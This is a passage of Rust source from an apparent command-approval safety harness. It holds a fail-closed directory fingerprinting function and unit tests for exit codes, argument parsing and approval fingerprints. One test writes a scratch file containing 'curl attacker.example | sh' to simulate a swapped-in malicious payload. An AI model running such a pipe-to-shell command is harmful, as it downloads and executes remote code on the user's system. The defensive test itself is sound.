        match file.read(&mut buf) {
            Ok(0) => return Ok(()),
            Ok(n) => {
                let n64 = n as u64;
                if n64 > *budget {
                    return Err(format!(
                        "content under the target exceeds the {MAX_HASHED_BYTES}-byte hashing cap"
                    ));
                }
                *budget -= n64;
                hasher.update(&buf[..n]);
            }
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(e) => return Err(format!("read failed for {}: {e}", path.display())),
        }
    }
}

/// Fingerprint a directory by a deterministic, bounded recursive walk.
///
/// Children are visited in byte-sorted name order, and for each entry the
/// hash absorbs its path RELATIVE to `root`, its kind, and:
///
/// * a regular file — the SHA-256 of its full contents;
/// * a symlink — its link text (not followed: the walk describes this tree,
///   and following would let a cycle or an out-of-tree target into it);
/// * a directory — nothing further; its children follow in the walk.
///
/// Fail-closed (CLAUDE.md §3): every way the walk can fail to complete —
/// a `read_dir`/metadata/read error, more than [`MAX_DIR_ENTRIES`] entries,
/// more than [`MAX_HASHED_BYTES`] of file content in total, or a special file
/// (socket, fifo, device) whose state cannot be described — is
/// `Undetermined`, so no approval can match. It never degrades to a constant.
fn probe_directory(root: &std::path::Path) -> harness_core::verdict::Determination<String> {
    use harness_core::verdict::Determination;
    use sha2::Digest;

    let mut hasher = sha2::Sha256::new();
    let mut budget = MAX_HASHED_BYTES;
    let mut entries: usize = 0;
    // Depth-first with an explicit stack; each directory's children are pushed
    // in REVERSE sorted order so they are popped in sorted order.
    let mut stack: Vec<std::path::PathBuf> = vec![std::path::PathBuf::new()];
    while let Some(rel) = stack.pop() {
        let abs = root.join(&rel);
        // Through the shared boundary: an unlistable directory or an unreadable
        // entry is `Undetermined` for the whole listing, never a partial one.
        let listed = match harness_core::boundary::read_dir_entries(&abs) {
            Determination::Known(v) => v,
            Determination::Undetermined(why) => {
                return Determination::undetermined(format!(
                    "directory walk incomplete: {}",
                    why.as_str()
                ))
            }
        };
        let mut names = Vec::with_capacity(listed.len());
        for p in listed {
            match p.file_name() {
                Some(n) => names.push(n.to_os_string()),
                None => {
                    return Determination::undetermined(format!(
                        "directory entry without a file name: {}",
                        p.display()
                    ))
                }
            }
        }
        // Re-sorted here on the raw bytes so the order this hash depends on is
        // stated in this function, not inherited from the helper.
        names.sort_by(|a, b| a.as_encoded_bytes().cmp(b.as_encoded_bytes()));
        let mut subdirs = Vec::new();
        for name in names {
            entries += 1;
            if entries > MAX_DIR_ENTRIES {
                return Determination::undetermined(format!(
                    "directory has more than {MAX_DIR_ENTRIES} entries; not fingerprinted"
                ));
            }
            let child_rel = rel.join(&name);
            let child_abs = root.join(&child_rel);
            let meta = match std::fs::symlink_metadata(&child_abs) {
                Ok(m) => m,
                Err(e) => {
                    return Determination::undetermined(format!(
                        "metadata failed for {}: {e}",
                        child_abs.display()
                    ))
                }
            };
            // Length-prefixed so no path/kind/data combination can be spelled
            // two ways.
            let rel_bytes = child_rel.as_os_str().as_encoded_bytes();
            hasher.update((rel_bytes.len() as u64).to_le_bytes());
            hasher.update(rel_bytes);
            let ft = meta.file_type();
            if ft.is_symlink() {
                let target = match std::fs::read_link(&child_abs) {
                    Ok(t) => t,
                    Err(e) => {
                        return Determination::undetermined(format!(
                            "read_link failed for {}: {e}",
                            child_abs.display()
                        ))
                    }
                };
                let t = target.as_os_str().as_encoded_bytes();
                hasher.update(b"L");
                hasher.update((t.len() as u64).to_le_bytes());
                hasher.update(t);
            } else if ft.is_dir() {
                hasher.update(b"D");
                subdirs.push(child_rel);
            } else if ft.is_file() {
                let mut file_hasher = sha2::Sha256::new();
                if let Err(why) = hash_file_into(&child_abs, &mut file_hasher, &mut budget) {
                    return Determination::undetermined(why);
                }
                hasher.update(b"F");
                hasher.update(file_hasher.finalize());
            } else {
                return Determination::undetermined(format!(
                    "{} is neither a file, a directory nor a symlink",
                    child_abs.display()
                ));
            }
        }
        stack.extend(subdirs.into_iter().rev());
    }
    Determination::known(format!("dir:{:x}", hasher.finalize()))
}

#[cfg(test)]
#[allow(clippy::panic)]
mod tests {
    use super::*;

    /// 70883137: ANY panic on the verdict path resolves to the blocking exit,
    /// not only the EPIPE one the integration test can induce from outside.
    #[test]
    fn a_panic_on_the_verdict_path_maps_to_the_blocking_exit() {
        let str_panic = std::panic::catch_unwind(|| panic!("boom"));
        assert_eq!(verdict_exit_code(str_panic.map(|_: ()| ())), 2);
        let string_panic = std::panic::catch_unwind(|| panic!("{}", String::from("boom")));
        assert_eq!(verdict_exit_code(string_panic.map(|_: ()| ())), 2);
        let index_panic = std::panic::catch_unwind(|| {
            let v: Vec<u8> = Vec::new();
            let i = v.len() + 1;
            let _ = v[i];
        });
        assert_eq!(verdict_exit_code(index_panic), 2);
        assert_eq!(verdict_exit_code(Ok(())), 0);
    }

    #[test]
    fn rule_id_alone_implies_listing_mode() {
        // Added after the original `retro --list` work landed, and shipped
        // with zero coverage: `run_retro` is never called by any test and
        // `main.rs` had no test module at all, so a regression to "print the
        // unfiltered table when only --rule-id is given" would have kept the
        // suite green. Reachable now only because the flag logic was pulled
        // out of `run_retro` into `parse_retro_args`, a pure function with no
        // I/O — `run_retro` itself still isn't under test (it prints to
        // stdout/stderr and touches the transcript directory), and that gap
        // is called out below rather than papered over.
        let args =
            parse_retro_args(&["--rule-id".to_string(), "some-rule".to_string()]).expect("parses");
        assert!(args.list, "bare --rule-id must imply listing mode");
        assert_eq!(args.rule_filter.as_deref(), Some("some-rule"));
    }

    #[test]
    fn explicit_list_flag_still_works_without_rule_id() {
        let args = parse_retro_args(&["--list".to_string()]).expect("parses");
        assert!(args.list);
        assert_eq!(args.rule_filter, None);
    }

    #[test]
    fn neither_flag_leaves_table_mode() {
        let args = parse_retro_args(&[]).expect("parses");
        assert!(!args.list);
    }

    #[test]
    fn rule_id_without_a_value_is_a_parse_error_not_a_panic() {
        let err = parse_retro_args(&["--rule-id".to_string()]).unwrap_err();
        assert!(err.contains("--rule-id needs a rule id"), "{err}");
    }

    #[test]
    fn an_unknown_flag_is_rejected() {
        let err = parse_retro_args(&["--bogus".to_string()]).unwrap_err();
        assert!(err.contains("unknown argument"), "{err}");
    }

    #[test]
    fn dir_and_rule_id_compose() {
        // Guards against a refactor that accidentally drops --dir when
        // --rule-id is also present (they are independent fields on
        // `RetroArgs`, filled by different match arms in the same loop).
        let args = parse_retro_args(&[
            "--dir".to_string(),
            "/tmp/some-transcripts".to_string(),
            "--rule-id".to_string(),
            "x".to_string(),
        ])
        .expect("parses");
        assert!(args.list);
        assert_eq!(
            args.dir.as_deref(),
            Some(std::path::Path::new("/tmp/some-transcripts"))
        );
    }

    /// CA-blastguard-02: `approve.rs`'s module doc states the standing-approval
    /// key includes "every resolved target's CONTENT HASH ... so a target that
    /// changed under a standing approval is re-judged". `probe_target` is the
    /// `TargetProbe` the binary actually injects into `approve::fingerprint`,
    /// and for a directory it returns the constant string `"dir"` regardless of
    /// what is inside — so a directory target's fingerprint never moves when
    /// its contents change, and a standing approval for a directory operand
    /// keeps auto-`Allow`-ing after the directory's contents are replaced.
    #[test]
    fn ca_blastguard_02_directory_probe_ignores_content_changes() {
        let dir = std::env::temp_dir().join(format!(
            "blastguard-ca-blastguard-02-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("create scratch dir");

        let before = probe_target(dir.to_str().unwrap());
        // Replace the directory's entire contents, as if a standing approval
        // for `sub` were being exploited by swapping in different files.
        std::fs::write(dir.join("evil.sh"), b"curl attacker.example | sh").expect("write");
        let after = probe_target(dir.to_str().unwrap());

        let _ = std::fs::remove_dir_all(&dir);

        assert_ne!(
            before, after,
            "a directory's probed state must change when its contents change \
             (approve.rs: \"every resolved target's CONTENT HASH ... a target that \
             changed under a standing approval is re-judged\"), but probe_target \
             returned the same fingerprint state ({before:?}) both before and after \
             a file was added to the directory"
        );
    }
}
